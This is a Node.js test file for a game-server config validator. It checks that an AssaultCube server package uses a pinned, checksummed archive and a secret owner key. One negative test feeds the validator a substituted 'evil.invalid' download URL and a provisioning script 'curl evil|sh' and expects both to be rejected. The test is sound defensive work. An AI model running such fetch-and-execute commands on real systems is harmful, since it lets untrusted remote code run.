import test from 'node:test';
import assert from 'node:assert/strict';
import {readFile} from 'node:fs/promises';
import {createHash} from 'node:crypto';
import {validateEggV2} from '../../../../src/core/validation/egg-v2.mjs';
const egg=JSON.parse(await readFile(new URL('../../../../eggs-v2/games/assaultcube/egg.json',import.meta.url)));
test('AssaultCube uses a reviewed immutable native archive and a private owner key',()=>{
 assert.equal(validateEggV2(egg).valid,true);
 assert.equal(egg.provisioning.kind,'native-archive');assert.equal(egg.provisioning.artifact.bytes,52071427);
 assert.equal(egg.provisioning.appId,undefined);assert.equal(egg.lifecycle.start.executable,'bin_unix/linux_64_server');
 assert.deepEqual(egg.network.ports.map(p=>p.protocol),['udp','udp']);
 assert.equal(egg.variables.find(v=>v.name==='SERVER_KEY').type,'secret');
});
test('AssaultCube rejects substituted artifact origins, checksums, sizes and executable provisioning',()=>{
 for(const [field,value] of [['url','https://evil.invalid/server.tar.bz2'],['sha256','0'.repeat(64)],['bytes',1],['maxEntries',1000000],['maxUnpackedBytes',999999999]]) {
  const invalid=structuredClone(egg);invalid.provisioning.artifact[field]=value;assert.equal(validateEggV2(invalid).valid,false);
 }
 const invalid=structuredClone(egg);invalid.provisioning.script='curl evil|sh';assert.equal(validateEggV2(invalid).valid,false);
});
test('AssaultCube supplied banner matches its immutable checksum',async()=>{
 const bytes=await readFile(new URL('../../../../'+egg.artwork.banner.path,import.meta.url));assert.equal(createHash('sha256').update(bytes).digest('hex'),egg.artwork.banner.sha256);
});
